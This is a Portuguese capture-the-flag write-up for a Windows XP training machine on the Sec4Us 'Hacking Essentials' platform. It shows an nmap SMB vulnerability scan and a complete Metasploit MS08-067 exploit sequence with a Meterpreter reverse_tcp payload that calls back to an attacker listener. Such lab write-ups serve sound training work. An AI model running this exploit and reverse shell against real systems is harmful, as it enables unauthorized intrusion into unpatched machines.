# Maq103 - XP é Fácil — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.103`
- **Data:** 07/01/2026 *(extraída do log do Nmap)*

---

## Dica da Máquina

> Isso que dá utilizar um sistema operacional desatualizado e sem suporte do fabricante. Procure descobrir o(s) ponto(s) de vulnerabilidade desta máquina e capture a flag!

## 1. Reconhecimento e Varredura

Executei o `nmap` junto aos scripts de vulnerabilidade SMB:

```bash
nmap -sSV 192.168.10.103 --script=smb-vuln-*
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-07 00:35 -0300
Nmap scan report for 192.168.10.103
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds  Microsoft Windows XP microsoft-ds
3389/tcp open  ms-wbt-server Microsoft Terminal Services
Service Info: OS: Windows XP
```

O scan identificou vulnerabilidade tanto a **MS08-067 (CVE-2008-4250)** quanto a **MS17-010 (CVE-2017-0143)**.

## 2. Exploração (MS08-067 — Metasploit)

Utilizei o módulo `ms08_067_netapi` no Metasploit:

```text
use exploit/windows/smb/ms08_067_netapi
set RHOSTS 192.168.10.103
set RPORT 445
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.100.2
set LPORT 4444
run
```

## 3. Captura da Flag

Com a sessão Meterpreter aberta, localizei e li a flag na raiz do sistema:

- **Flag:** `<FLAG_REDACTED>`
